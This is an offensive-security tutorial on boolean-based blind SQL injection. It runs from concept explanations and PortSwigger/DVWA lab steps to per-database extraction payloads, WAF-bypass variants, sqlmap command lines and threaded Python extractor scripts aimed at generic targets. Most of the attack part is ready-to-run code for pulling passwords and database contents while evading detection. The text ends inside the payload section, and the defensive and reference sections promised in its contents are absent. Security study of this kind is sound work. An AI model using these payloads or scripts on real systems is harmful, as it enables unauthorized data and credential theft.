<p>
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CRITICAL</span>&nbsp;
<span style="background:#f57c00;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CWE-89</span>&nbsp;
<span style="background:#7b1fa2;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CAPEC-7</span>&nbsp;
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CVSS 9.8</span>&nbsp;
<span style="background:#1565c0;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">OWASP A05:2025</span>
</p>

# Boolean-Based Blind SQL Injection

**CAT-01 > SQL Injection > Boolean-Based Blind**

---

## Table of Contents

1. [Overview](#overview)
2. [Understanding From Zero](#understanding-from-zero)
3. [Attack Surface Identification](#attack-surface-identification)
4. [How It Works](#how-it-works)
5. [Detection and Validation](#detection-and-validation)
6. [Beginner Lab Walkthrough](#beginner-lab-walkthrough)
7. [Techniques](#techniques)
8. [Tactics (MITRE ATT&CK Mapping)](#tactics-mitre-attck-mapping)
9. [Tools](#tools)
10. [Payload Crafting](#payload-crafting)
11. [Exploitation (Step-by-Step)](#exploitation-step-by-step)
12. [Detection Evasion](#detection-evasion)
13. [Variations and Edge Cases](#variations-and-edge-cases)
14. [Modern Stack Specifics](#modern-stack-specifics)
15. [Real-World Examples](#real-world-examples)
16. [Skill Progression Path](#skill-progression-path)
17. [Defensive Countermeasures](#defensive-countermeasures)
18. [References](#references)
19. [AI Agent Metadata](#ai-agent-metadata)

---

## Overview

When an application constructs SQL queries by concatenating user-supplied input without parameterization, an attacker can inject conditional SQL expressions that alter the query's boolean logic. In boolean-based blind SQL injection, the injected condition forces the database to evaluate a true-or-false question, and the application leaks the answer through an observable behavioral difference -- a change in page content, response size, HTTP status code, or the presence of a specific HTML element. The attacker never sees query results directly. Instead, they reconstruct data one character (or one bit) at a time by asking hundreds of binary questions: "Is the first character of the admin password greater than 'm'?" If true, the page renders normally. If false, the page changes. By halving the search space with each question (binary search), the attacker extracts each character in approximately 7 HTTP requests.

The root cause is identical to all SQL injection: failure to separate data from code. The application treats attacker-controlled input as part of the SQL command structure rather than as a literal data value. What distinguishes boolean-based blind from classic SQL injection is the absence of visible output -- no query results displayed, no error messages leaked. The "blind" qualifier means the attacker must infer information through side channels rather than reading it directly from the response.

The prerequisite is minimal: any parameter whose value is interpolated into a SQL WHERE clause, ORDER BY, HAVING, or similar conditional context. This includes URL query parameters, POST body fields, HTTP headers (User-Agent, Referer, X-Forwarded-For, Cookie), JSON API fields, GraphQL arguments, and path segments. The parameter need not be the primary one -- analytics tracking cookies, sort-order fields, and pagination offsets are frequent vectors because developers consider them low-risk and skip sanitization.

Impact is identical to unrestricted SQL injection: full database read access (credentials, PII, financial records, session tokens), potential data modification or deletion, and in some database configurations (MSSQL with xp_cmdshell, PostgreSQL with COPY TO PROGRAM), escalation to operating system command execution. The only practical difference is speed -- blind extraction is slower than UNION-based injection, but automated tools like sqlmap reduce a 20-character password extraction from hours of manual work to under 60 seconds.

Boolean-based blind SQL injection has been present in the OWASP Top 10 continuously since 2004 and in the CWE Top 25 every year from 2019 through 2025. CAPEC-7 rates the likelihood of attack as High and skill required as Medium. CWE-89 rates exploitability as High. Resources required: none.

---

## Understanding From Zero

### The Core Concept (No Jargon)

Imagine a locked building with a doorbell. You cannot see inside, and nobody will open the door to show you anything. But the doorbell has a peculiar behavior: when you ring it with a TRUE statement, the light above the door turns green. When you ring it with a FALSE statement, the light stays off.

You cannot ask the building to hand you the combination to the safe. But you CAN ask yes-or-no questions:

- "Is the first digit of the combination greater than 5?" Green light = yes.
- "Is it greater than 7?" No light = no.
- "Is it greater than 6?" Green light = yes.
- "Is it equal to 7?" Green light = yes.

Four questions, and you know the first digit is 7. Repeat for each digit. That is boolean-based blind SQL injection: asking a database yes-or-no questions through a web application that unintentionally reveals the answers through behavioral changes.

### What's Actually Happening (Technical)

The application has code like this (PHP example):

```php
// VULNERABLE: user input concatenated into SQL
$trackingId = $_COOKIE['TrackingId'];
$query = "SELECT * FROM tracking WHERE id = '" . $trackingId . "'";
$result = mysqli_query($conn, $query);
if (mysqli_num_rows($result) > 0) {
    echo '<p>Welcome back!</p>';
}
```

When the user sends a normal cookie value `abc123`, the query becomes:

```sql
SELECT * FROM tracking WHERE id = 'abc123'
```

When the attacker sends `abc123' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='s' --`, the query becomes:

```sql
SELECT * FROM tracking WHERE id = 'abc123' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='s' --'
```

If the first character of the admin password IS `s`, the AND condition is true, the row is returned, and "Welcome back!" appears. If NOT, the AND makes the overall WHERE clause false, no row is returned, and "Welcome back!" is absent. The attacker sees the difference and knows the character.

### Why The Application Doesn't Stop This

The application trusts the input. It assumes the cookie value is just a tracking ID -- a harmless string. It never validates that the value contains only alphanumeric characters, and it concatenates the raw value directly into the SQL string. The database parser cannot distinguish between the developer's intended SQL structure and the attacker's injected SQL because they are delivered as a single undifferentiated string.

Error message suppression does not help. CAPEC-7 explicitly states: "Although suppressing database error messages are considered best practice, the suppression alone is not sufficient to prevent SQL Injection. Blind SQL Injection is a form of SQL Injection that overcomes the lack of error messages."

### What An Attacker Can Do

1. **Extract all database contents** -- usernames, password hashes, email addresses, credit card data, session tokens, API keys, PII
2. **Bypass authentication** -- extract admin credentials, or inject always-true conditions
3. **Modify or delete data** -- if stacked queries are supported (MSSQL, PostgreSQL)
4. **Escalate to OS command execution** -- via `xp_cmdshell` (MSSQL), `COPY TO PROGRAM` (PostgreSQL), `INTO OUTFILE` (MySQL)
5. **Pivot to other systems** -- extracted credentials frequently grant access to other services (credential reuse)

---

## Attack Surface Identification

### Classic Injection Points

| Vector | Example | Risk Level |
|--------|---------|------------|
| URL query parameter | `?id=1`, `?search=term`, `?page=2` | High |
| POST body field | `username=admin&password=test` | High |
| Cookie value | `Cookie: TrackingId=abc123; session=xyz` | High |
| HTTP header | `User-Agent: Mozilla/5.0...`, `X-Forwarded-For: 127.0.0.1` | Medium-High |
| URL path segment | `/api/users/123/profile` | Medium |
| Sort/order parameter | `?sort=name&order=asc` | Medium |
| Pagination | `?limit=10&offset=20` | Medium |
| Referer header | `Referer: https://example.com/page` | Medium |

### Modern API Injection Points

| Vector | Example | Notes |
|--------|---------|-------|
| JSON body | `{"query": "search term"}` | Most common modern vector |
| GraphQL argument | `{ user(id: "123") { name } }` | Filter/where clauses especially |
| REST filter | `/api/items?filter[status]=active` | ORM-mapped filter parameters |
| GraphQL variable | `{"variables": {"id": "123"}}` | Often less validated than inline |
| WebSocket message | `{"action": "search", "term": "xyz"}` | Rarely tested by scanners |

### ORM Context Injection Points

| ORM | Vulnerable Pattern | CVE Example |
|-----|-------------------|-------------|
| Django | `extra()`, `raw()` with f-strings, JSONField `values()` | CVE-2024-42005 |
| Rails ActiveRecord | `annotate()`, `optimizer_hints()`, string interpolation in `where()` | CVE-2023-22794 |
| Prisma | `$queryRawUnsafe()`, string concatenation in `$queryRaw()` | -- |
| Sequelize | Template literals in `query()`, operator injection | CVE-2019-10748 |
| Hibernate/JPA | String concatenation in HQL `createQuery()` | -- |
| TypeORM | Raw query with string interpolation | -- |
| GORM (Go) | `fmt.Sprintf` in `Raw()` | -- |
| Navidrome | LIKE-based parameter injection (wildcard) | CVE-2024-47062 |

### Technology Indicators and Recon

```bash
# Identify technology stack (helps choose DB-specific payloads)
whatweb target.com
wappalyzer target.com

# Look for parameter patterns suggesting SQL backend
# Sort/filter params, search boxes, login forms, API endpoints with IDs
# Check for cookies that look like they feed into queries

# Common indicators of SQL backend:
# - Numeric IDs in URLs (?id=123)
# - Search functionality returning structured results
# - Error messages containing SQL keywords (even partial)
# - Response changes when appending a single quote
```

---

## How It Works

### Attack Flow

```mermaid
flowchart TD
    A["Identify injectable parameter"] --> B["Send TRUE condition: ' AND 1=1--"]
    B --> C{"Response differs from baseline?"}
    C -->|"No"| D["Not injectable or different context"]
    C -->|"Yes"| E["Send FALSE condition: ' AND 1=2--"]
    E --> F{"Response matches baseline (false)?"}
    F -->|"No"| D
    F -->|"Yes"| G["Boolean blind SQLi confirmed"]
    G --> H["Determine DB type via fingerprint queries"]
    H --> I["Enumerate tables via boolean questions"]
    I --> J["Enumerate columns via boolean questions"]
    J --> K["Extract data character-by-character"]
    K --> L["Binary search: ASCII(SUBSTR(data,pos,1))>mid"]
    L --> M{"TRUE response?"}
    M -->|"Yes"| N["low = mid + 1"]
    M -->|"No"| O["high = mid - 1"]
    N --> P{"low > high?"}
    O --> P
    P -->|"No"| L
    P -->|"Yes"| Q["Character found: chr(low)"]
    Q --> R{"More positions?"}
    R -->|"Yes"| K
    R -->|"No"| S["Complete value extracted"]
```

### Binary Search Explanation

ASCII printable characters range from 32 (space) to 126 (~). Binary search halves this range with each query:

```
Target character: 's' (ASCII 115)

Query 1: ASCII(char) > 79?  YES  --> range narrows to 80-126
Query 2: ASCII(char) > 103? YES  --> range narrows to 104-126
Query 3: ASCII(char) > 115? NO   --> range narrows to 104-115
Query 4: ASCII(char) > 109? YES  --> range narrows to 110-115
Query 5: ASCII(char) > 112? YES  --> range narrows to 113-115
Query 6: ASCII(char) > 114? YES  --> range narrows to 115-115
Query 7: ASCII(char) = 115? YES  --> character is 's'

7 requests per character. For a 20-character password: 140 requests total.
Compare to linear brute force: up to 95 * 20 = 1,900 requests.
```

### DB-Specific Conditional Syntax

| Database | Boolean Conditional | Substring | ASCII | Comment |
|----------|-------------------|-----------|-------|---------|
| MySQL | `IF(cond, T, F)` | `SUBSTRING(s,p,l)` / `MID()` / `SUBSTR()` | `ASCII()` / `ORD()` | `-- ` (trailing space!) or `#` |
| PostgreSQL | `CASE WHEN cond THEN T ELSE F END` | `SUBSTRING(s FROM p FOR l)` | `ASCII()` | `--` |
| MSSQL | `CASE WHEN` / `IIF()` (2012+) | `SUBSTRING(s,p,l)` | `ASCII()` / `UNICODE()` | `--` |
| Oracle | `CASE WHEN` / `DECODE()` | `SUBSTR(s,p,l)` (NOT SUBSTRING) | `ASCII()` | `--` |
| SQLite | `CASE WHEN` / `IIF()` (3.32+) | `SUBSTR(s,p,l)` | `UNICODE()` (NOT ASCII) | `--` |

---

## Detection and Validation

### Probe Payloads (True/False Pairs)

Send these pairs and compare responses. Different responses confirm injection.

```sql
-- String context
' AND '1'='1        -- TRUE (normal behavior)
' AND '1'='2        -- FALSE (different behavior)

-- Numeric context
1 AND 1=1           -- TRUE
1 AND 1=2           -- FALSE

-- Parenthesized context
') AND ('1'='1      -- TRUE
') AND ('1'='2      -- FALSE

-- Double-parenthesized
')) AND (('1'='1    -- TRUE
')) AND (('1'='2    -- FALSE
```

### Response Differential Analysis

| Signal Type | TRUE Indicator | FALSE Indicator |
|------------|---------------|-----------------|
| Content-based | "Welcome back" present | "Welcome back" absent |
| Size-based | Response is 4532 bytes | Response is 4218 bytes |
| Status-based | HTTP 200 | HTTP 302 or 500 |
| JSON-based | `{"results": [...data...]}` | `{"results": []}` |
| Redirect-based | No redirect | Redirect to /error |

### Automated Detection

```bash
# sqlmap -- detect boolean blind injection
sqlmap -u "http://target.com/page?id=1" --technique=B --batch

# sqlmap -- cookie-based injection (PortSwigger TrackingId pattern)
sqlmap -u "http://target.com/" --cookie="TrackingId=abc*" --technique=B --batch

# sqlmap -- header injection
sqlmap -u "http://target.com/page" --headers="X-Forwarded-For: 1*" --technique=B --level=3 --batch

# sqlmap -- JSON body
sqlmap -u "http://target.com/api/search" --data='{"query":"test"}' --technique=B --batch

# ghauri -- alternative to sqlmap with better WAF bypass
ghauri -u "http://target.com/page?id=1" --technique=B --dbs
```

---

## Beginner Lab Walkthrough

### DVWA Setup (Docker)

```bash
# Launch DVWA in Docker
docker run -d -p 8080:80 --name dvwa vulnerables/web-dvwa

# Access at http://localhost:8080
# Default credentials: admin / password
# Navigate to: DVWA Security > Set to "Low"
# Navigate to: SQL Injection (Blind)
```

### PortSwigger Lab: "Blind SQL injection with conditional responses"

**Lab URL:** https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses

**Step 1: Identify the injection point**

Open Burp Suite, browse the lab application, and observe the `TrackingId` cookie in requests. Note that when you visit pages, a "Welcome back!" message appears.

**Step 2: Test for boolean blind SQLi**

In Burp Repeater, modify the cookie:

```
Cookie: TrackingId=abc' AND '1'='1
```
Response contains "Welcome back!" -- TRUE condition works.

```
Cookie: TrackingId=abc' AND '1'='2
```
Response does NOT contain "Welcome back!" -- FALSE condition changes behavior. Injection confirmed.

**Step 3: Confirm the target table and user exist**

```
Cookie: TrackingId=abc' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```
"Welcome back!" appears. The `users` table exists, and the `administrator` user exists.

**Step 4: Determine password length**

```
Cookie: TrackingId=abc' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>19)='a
```
"Welcome back!" -- length is greater than 19.

```
Cookie: TrackingId=abc' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>20)='a
```
No "Welcome back!" -- length is NOT greater than 20. Password is exactly 20 characters.

**Step 5: Extract the password**

**Option A — Burp Intruder (requires Burp Suite Pro):**

Configure Cluster Bomb attack:
- Position 1: character position (1-20)
- Position 2: character value (a-z, 0-9)

```
Cookie: TrackingId=abc' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),{1},1)='{2}
```

Grep Match for "Welcome back" — matched responses reveal each character.

> **Note:** Cluster Bomb attack type is a Burp Suite Professional feature.
> Burp Community Edition limits Intruder to single-thread and no Cluster Bomb.

**Option B — Free alternative (Python script, no Burp Pro needed):**

```python
import requests

url = "https://TARGET.web-security-academy.net/"
charset = "abcdefghijklmnopqrstuvwxyz0123456789"
password = ""

for pos in range(1, 21):
    for char in charset:
        cookies = {
            "TrackingId": f"abc' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),{pos},1)='{char}",
            "session": "YOUR_SESSION_COOKIE"
        }
        r = requests.get(url, cookies=cookies)
        if "Welcome back" in r.text:
            password += char
            print(f"[+] Position {pos}: {char}  (password so far: {password})")
            break

print(f"\n[*] Admin password: {password}")
```

Run: `python3 extract.py` — takes ~2 minutes for a 20-character password.

**Option C — Manual Repeater iteration:**

Use Burp Repeater (free) — manually change the position and character in each request. Slow (720 requests worst case) but works without Pro. Use binary search to reduce to ~140 requests:

```
-- Is char > 'm'? (narrows to a-m or n-z)
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1) > 'm
-- Then narrow further: > 't'? > 'p'? etc.
```

**Step 6: Understand what happened**

Each request asked the database: "Is the Nth character of the admin password equal to X?" The database evaluated this as part of the WHERE clause. When true, the tracking query returned a row, and the application displayed "Welcome back!" When false, no row was returned, and the message was absent.

### Common Beginner Mistakes

1. **Forgetting to close the string context** -- the injected payload must produce valid SQL
2. **Not identifying the comment style** -- MySQL requires a space after `--`; use `#` as alternative
3. **Using `OR 1=1` carelessly** -- OWASP explicitly warns this can modify UPDATE/DELETE queries and cause data loss
4. **Not establishing a stable baseline** -- dynamic content (timestamps, CSRF tokens) can cause false positives
5. **Testing with `AND 1=1` when the original query returns no rows** -- the AND makes no difference on an empty result

---

## Techniques

### Level 0: Understanding the Concept

At this level, the attacker understands that SQL queries can be manipulated through user input, and that different responses indicate true/false conditions.

```sql
-- The most basic boolean probe
' AND '1'='1     -- Does the page change?
' AND '1'='2     -- Does it change differently?
```

### Level 1: First Boolean Probe and Basic Extraction

```sql
-- Confirm injection exists
' AND 1=1--                                       -- TRUE condition
' AND 1=2--                                       -- FALSE condition

-- Determine if a specific table exists
' AND (SELECT COUNT(*) FROM users)>0--            -- TRUE if users table exists

-- Extract first character of a value (linear search)
' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='a'--
' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='b'--
-- ... continue through alphabet until TRUE response

-- Determine string length
' AND LENGTH((SELECT password FROM users WHERE username='admin'))>10--
' AND LENGTH((SELECT password FROM users WHERE username='admin'))=20--
```

### Level 2: Binary Search Optimization and Multi-DB Syntax

```sql
-- Binary search (7 requests per character instead of up to 95)
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>79--    -- midpoint of 32-126
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>103--   -- narrow further
-- Continue halving until exact value found

-- MySQL: use ORD + MID as synonyms
' AND ORD(MID((SELECT password FROM users LIMIT 1),1,1))>79--

-- PostgreSQL: use CASE WHEN (no IF function)
' AND (CASE WHEN ASCII(SUBSTRING(current_database(),1,1))>79 THEN TRUE ELSE FALSE END)--

-- MSSQL: use TOP 1 instead of LIMIT
' AND ASCII(SUBSTRING((SELECT TOP 1 password FROM users),1,1))>79--

-- Oracle: use SUBSTR (not SUBSTRING) and ROWNUM
' AND ASCII(SUBSTR((SELECT password FROM users WHERE ROWNUM=1),1,1))>79--

-- SQLite: use UNICODE instead of ASCII
' AND UNICODE(SUBSTR((SELECT password FROM users LIMIT 1),1,1))>79--
```

### Level 3: WAF Bypass, ORM Exploitation, and API Context

```sql
-- Comment-based space replacement (bypasses basic WAFs)
'/**/AND/**/ASCII(SUBSTRING(database(),1,1))>79--

-- MySQL version comments (executes on MySQL 5.0+, WAF sees as comment)
'/*!50000AND*/ASCII(/*!50000SUBSTRING*/(database(),1,1))>79--

-- Function synonym substitution (when SUBSTRING is blocked)
' AND ORD(MID(database(),1,1))>79--                          -- MySQL
' AND HEX(MID(database(),1,1))>'4F'--                        -- hex comparison

-- Hex encoding to avoid quotes
' AND SUBSTRING(database(),1,1)=0x75--                        -- 0x75 = 'u'
' AND SUBSTRING(database(),1,1)=CHAR(117)--                   -- CHAR(117) = 'u'

-- JSON body injection
-- POST: {"username": "admin' AND ASCII(SUBSTRING(database(),1,1))>79-- -"}

-- GraphQL injection
-- {"query": "{ user(id: \"1' AND ASCII(SUBSTRING(database(),1,1))>79-- -\") { name } }"}

-- Django ORM filter oracle (no SQL injection needed)
-- GET /api/articles/?created_by__user__password__startswith=pbkdf2_sha256
```

### Level 4: Bit Shifting, Huffman Optimization, and JSON-in-SQL Bypass

```sql
-- Bit shifting: extract each bit individually (exactly 7 requests per ASCII character)
' AND (ASCII(SUBSTR(user(),1,1)) >> 7)=0--     -- test bit 7 (MSB)
' AND (ASCII(SUBSTR(user(),1,1)) >> 6)=1--     -- test accumulated value after shift
' AND (ASCII(SUBSTR(user(),1,1)) >> 5)=3--     -- continue for all 7 bits
' AND (ASCII(SUBSTR(user(),1,1)) >> 4)=7--
' AND (ASCII(SUBSTR(user(),1,1)) >> 3)=14--
' AND (ASCII(SUBSTR(user(),1,1)) >> 2)=28--
' AND (ASCII(SUBSTR(user(),1,1)) >> 1)=57--

-- Bitwise AND alternative (when >> is filtered)
' AND (ASCII(SUBSTR(user(),1,1)) & 128)=0--    -- test bit 7
' AND (ASCII(SUBSTR(user(),1,1)) & 64)=64--    -- test bit 6
' AND (ASCII(SUBSTR(user(),1,1)) & 32)=32--    -- test bit 5

-- Mathematical equivalent (when bitwise operators are filtered)
' AND FLOOR(ASCII(SUBSTR(user(),1,1)) / 128) = 0--    -- bit 7
' AND FLOOR(ASCII(SUBSTR(user(),1,1)) / 64) % 2 = 1-- -- bit 6

-- JSON-in-SQL WAF bypass (Claroty Team82 research, bypassed 5 major WAFs)
-- PostgreSQL:
' OR '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb--
-- MySQL:
' OR JSON_EXTRACT('{"id":14}','$.id')=14--
-- SQLite:
' OR json_extract('{"a":1}','$.a')=1--
-- MSSQL:
' OR JSON_VALUE('{"name":"admin"}','$.name')='admin'--

-- Combined: JSON bypass + boolean blind extraction (PostgreSQL)
' AND (SELECT CASE WHEN ASCII(SUBSTRING(current_database(),1,1))>96
  THEN '{"a":1}'::jsonb <@ '{"a":1}'::jsonb ELSE FALSE END)--
```

### Level 5: Hakuin ML Optimization, Protocol-Level Smuggling, and WAFFLED

**Hakuin ML-Optimized Extraction:**

```python
from hakuin import Requester, BooleanBlindExfiltrator
from hakuin.dbms import MySQL

class TargetRequester(Requester):
    def request(self, payload):
        import requests
        r = requests.get(
            "http://target.com/page",
            params={"id": f"1' AND ({payload})-- -"},
            cookies={"session": "abc123"}
        )
        return "Welcome" in r.text

requester = TargetRequester()
exfiltrator = BooleanBlindExfiltrator(requester, dbms=MySQL)

# ML-optimized schema extraction (6x faster than binary search)
tables = exfiltrator.extract_table_names()
columns = exfiltrator.extract_column_names("users")
data = list(exfiltrator.extract_rows("users", ["username", "password"]))
```

Hakuin uses probabilistic language models trained on millions of real database schemas (Stack Exchange data) to predict likely table/column names. Instead of binary search (7 requests/character), adaptive Huffman-like coding reduces extraction to ~4.2 requests/character for English text and even fewer for predictable schema names. For columns with limited value sets (e.g., status fields), speedup reaches 26x.

**Protocol-Level SQL Smuggling (DEF CON 32, Paul Gerste, 2024):**

Exploits binary protocol vulnerabilities in database drivers. A 4GB string overflows PostgreSQL's wire protocol message size field, causing the remaining bytes to be interpreted as a new SQL command. This bypasses all application-level defenses because the injection occurs at the protocol level, below the ORM/parameterization layer. Attack vectors include compression, WebSocket framing, and HTTP request fragmentation.

**WAFFLED Automated Parsing Discrepancy Discovery (ACSAC 2025):**

Grammar-based fuzzer that discovers WAF bypasses by mutating HTTP envelope structure (Content-Type, boundaries, encoding) while keeping the attack payload intact. Found 1,207 confirmed bypasses across Cloudflare, Google Cloud Armor, AWS WAF, Azure WAF, and ModSecurity CRS 3.3. The key insight: WAF vendors must perfectly replicate every backend parser's behavior -- an impossible task given web framework diversity.

---

## Tactics (MITRE ATT&CK Mapping)

| ATT&CK Tactic | Technique | Boolean Blind SQLi Application |
|---------------|-----------|-------------------------------|
| Reconnaissance (TA0043) | Active Scanning (T1595) | Probe parameters with true/false conditions to identify injection points |
| Initial Access (TA0001) | Exploit Public-Facing Application (T1190) | Inject SQL through web application input fields |
| Credential Access (TA0006) | OS Credential Dumping (T1003) | Extract password hashes from database tables |
| Collection (TA0009) | Data from Information Repositories (T1213) | Extract PII, financial data, session tokens from database |
| Exfiltration (TA0010) | Exfiltration Over Web Service (T1567) | Extract data through boolean-differential HTTP responses or DNS OOB |
| Impact (TA0040) | Data Manipulation (T1565) | Modify/delete database records via stacked queries |
| Privilege Escalation (TA0004) | Exploitation for Privilege Escalation (T1068) | SQLi to xp_cmdshell (MSSQL) or COPY TO PROGRAM (PostgreSQL) for RCE |

---

## Tools

### Tool Comparison

| Tool | Type | Boolean Blind | Key Strength | Speed | URL |
|------|------|---------------|-------------|-------|-----|
| sqlmap | Comprehensive | Yes (`--technique=B`) | Auto-detection, tamper scripts, 6 technique types | Fast (threaded) | https://github.com/sqlmapproject/sqlmap |
| Burp Intruder | Manual/Semi-auto | Yes (Cluster Bomb) | Visual response comparison, Grep Match | Manual | https://portswigger.net/burp |
| ghauri | Lightweight | Yes (`--technique=B`) | Better WAF bypass than sqlmap in some cases | Moderate | https://github.com/r0oth3x49/ghauri |
| Hakuin | ML-optimized | Yes | 6-26x faster via probabilistic models | Fastest | https://github.com/pruzko/hakuin |
| xxblind | Multi-strategy | Yes | 5 optimization levels (linear to dictionary) | Variable | https://github.com/secgroup/xxblind |
| bbqsql | Blind-specific | Yes | Semi-automated, configurable comparison | Moderate | https://github.com/Blind-Sql-Bitshifting/bbqsql |

### Deep Dive: sqlmap --technique=B

```bash
# Basic boolean blind detection
sqlmap -u "http://target.com/page?id=1" --technique=B --batch

# Cookie-based injection
sqlmap -u "http://target.com/" --cookie="TrackingId=xyz*" --technique=B --batch

# String matching (key for reliable boolean detection)
sqlmap -u "http://target.com/page?id=1" --technique=B --string="Welcome back" --batch

# Negative string matching
sqlmap -u "http://target.com/page?id=1" --technique=B --not-string="error" --batch

# HTTP status code matching
sqlmap -u "http://target.com/page?id=1" --technique=B --code=200 --batch

# Full extraction with threading
sqlmap -u "http://target.com/page?id=1" --technique=B --threads=8 --batch -D dbname -T users --dump

# WAF bypass with tamper scripts
sqlmap -u "http://target.com/page?id=1" --technique=B --tamper=space2comment,between,randomcase --batch

# High detection level (tests cookies at level 2, headers at level 3)
sqlmap -u "http://target.com/page?id=1" --technique=B --level=3 --risk=2 --batch

# From Burp request file
sqlmap -r request.txt --technique=B --string="Welcome" --threads=5 --batch

# Text-only comparison (strips HTML for cleaner diff)
sqlmap -u "http://target.com/page?id=1" --technique=B --text-only --batch

# Title-based comparison
sqlmap -u "http://target.com/page?id=1" --technique=B --titles --batch

# Predict output (statistical optimization)
sqlmap -u "http://target.com/page?id=1" --technique=B --predict-output --batch

# JSON body injection
sqlmap -u "http://target.com/api/search" --data='{"query":"test"}' --technique=B --batch

# Header injection with custom marker
sqlmap -u "http://target.com/page" --headers="X-Forwarded-For: 127.0.0.1*" --technique=B --level=3 --batch
```

**Key sqlmap Flags for Boolean Blind:**

| Flag | Purpose |
|------|---------|
| `--technique=B` | Restrict to boolean-based blind only |
| `--string=STR` | String present in TRUE responses |
| `--not-string=STR` | String present in FALSE responses |
| `--code=CODE` | HTTP status code indicating TRUE |
| `--text-only` | Strip HTML, compare text content only |
| `--titles` | Compare page titles only |
| `--threads=N` | Parallel extraction threads (max 10) |
| `--predict-output` | Statistical character prediction for fewer queries |
| `--level=1-5` | Detection depth: 2=cookies, 3=User-Agent/Referer, 5=all headers |
| `--risk=1-3` | Payload aggressiveness: 2=heavy queries, 3=OR-based (can modify data) |
| `--tamper=SCRIPT` | Apply WAF bypass transformation scripts |

### Deep Dive: Custom Python Binary Search Script

```python
#!/usr/bin/env python3
"""
Boolean Blind SQL Injection Extractor
Binary search: 7 requests per character (ASCII range)
Supports threading for parallel position extraction
"""

import requests
import sys
from concurrent.futures import ThreadPoolExecutor

# --- Configuration ---
TARGET_URL = "http://target.com/page"
PARAM_NAME = "id"
TRUE_INDICATOR = "Welcome"       # String present in TRUE response
COOKIE = {"session": "abc123"}
PROXY = {"http": "http://127.0.0.1:8080"}  # Route through Burp

# Injection template -- modify per target
PAYLOAD_TPL = "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),{pos},1)){op}{val}-- -"


def send_probe(pos, op, val):
    """Send boolean probe, return True if condition is TRUE."""
    payload = PAYLOAD_TPL.format(pos=pos, op=op, val=val)
    r = requests.get(
        TARGET_URL,
        params={PARAM_NAME: payload},
        cookies=COOKIE,
        proxies=PROXY,
        timeout=10
    )
    return TRUE_INDICATOR in r.text


def extract_char(pos):
    """Extract one character at given position via binary search."""
    lo, hi = 32, 126                       # printable ASCII range
    while lo <= hi:
        mid = (lo + hi) // 2
        if send_probe(pos, ">", mid):      # char > mid?
            lo = mid + 1
        else:
            if send_probe(pos, "=", mid):  # char == mid?
                return chr(mid)
            hi = mid - 1
    return None


def extract_string(length=32, workers=4):
    """Extract full string with optional parallelism."""
    result = {}
    with ThreadPoolExecutor(max_workers=workers) as pool:
        futures = {pool.submit(extract_char, p): p for p in range(1, length + 1)}
        for fut in futures:
            pos = futures[fut]
            ch = fut.result()
            if ch:
                result[pos] = ch
                assembled = ''.join(result.get(i, '?') for i in range(1, max(result) + 1))
                sys.stdout.write(f"\r[+] {assembled}")
                sys.stdout.flush()
    print()
    return ''.join(result.get(i, '') for i in range(1, length + 1)).rstrip('\x00')


if __name__ == "__main__":
    print("[*] Boolean Blind SQLi Extractor (binary search)")
    print(f"[*] Target: {TARGET_URL}")
    password = extract_string(length=20, workers=4)
    print(f"[+] Extracted: {password}")
```

---

## Payload Crafting

### Basic Probes (15 payloads)

```sql
' AND '1'='1                              -- TRUE: string context, no comment needed
' AND '1'='2                              -- FALSE: string context baseline
' AND 1=1--                               -- TRUE: numeric comparison, comment terminates
' AND 1=2--                               -- FALSE: numeric comparison
1 AND 1=1                                 -- TRUE: numeric context (no quotes)
1 AND 1=2                                 -- FALSE: numeric context
') AND ('1'='1                            -- TRUE: single-parenthesis context
') AND ('1'='2                            -- FALSE: single-parenthesis context
')) AND (('1'='1                          -- TRUE: double-parenthesis context
')) AND (('1'='2                          -- FALSE: double-parenthesis context
' OR '1'='1                               -- TRUE: always true (CAUTION: can affect UPDATE/DELETE)
' OR '1'='2                               -- FALSE: depends on original query
1 OR 1=1                                  -- TRUE: numeric OR context
1>0                                       -- TRUE: mathematical confirmation (no keywords)
2-1                                       -- TRUE: arithmetic evaluation test (?id=1 vs ?id=2-1)
```

### Intermediate: SUBSTRING/ASCII Extraction Per DB (15 payloads)

```sql
-- MySQL: extract first char of database name
' AND ASCII(SUBSTRING(database(),1,1))>96--                         -- is it lowercase? (a=97)
' AND ASCII(MID(database(),1,1))=116--                              -- is it 't'? (116)
' AND ORD(MID(database(),1,1))>96--                                 -- ORD synonym for ASCII

-- PostgreSQL: extract first char of current database
' AND ASCII(SUBSTRING(current_database(),1,1))>96--                 -- lowercase check
' AND ASCII(SUBSTRING(current_database() FROM 1 FOR 1))>96--       -- SQL-standard FROM/FOR syntax

-- MSSQL: extract first char of database name
' AND ASCII(SUBSTRING(DB_NAME(),1,1))>96--                          -- DB_NAME() function
' AND ASCII(SUBSTRING((SELECT TOP 1 name FROM sysdatabases),1,1))>96--  -- enumerate databases

-- Oracle: extract first char of user
' AND ASCII(SUBSTR(USER,1,1))>96--                                  -- USER function, SUBSTR not SUBSTRING
' AND ASCII(SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1),1,1))>64--  -- version banner

-- SQLite: extract first char of table name
' AND UNICODE(SUBSTR((SELECT tbl_name FROM sqlite_master WHERE type='table' LIMIT 1),1,1))>96--

-- Length determination (all DBs)
' AND LENGTH((SELECT password FROM users WHERE username='admin'))>10--  -- MySQL/PG/SQLite
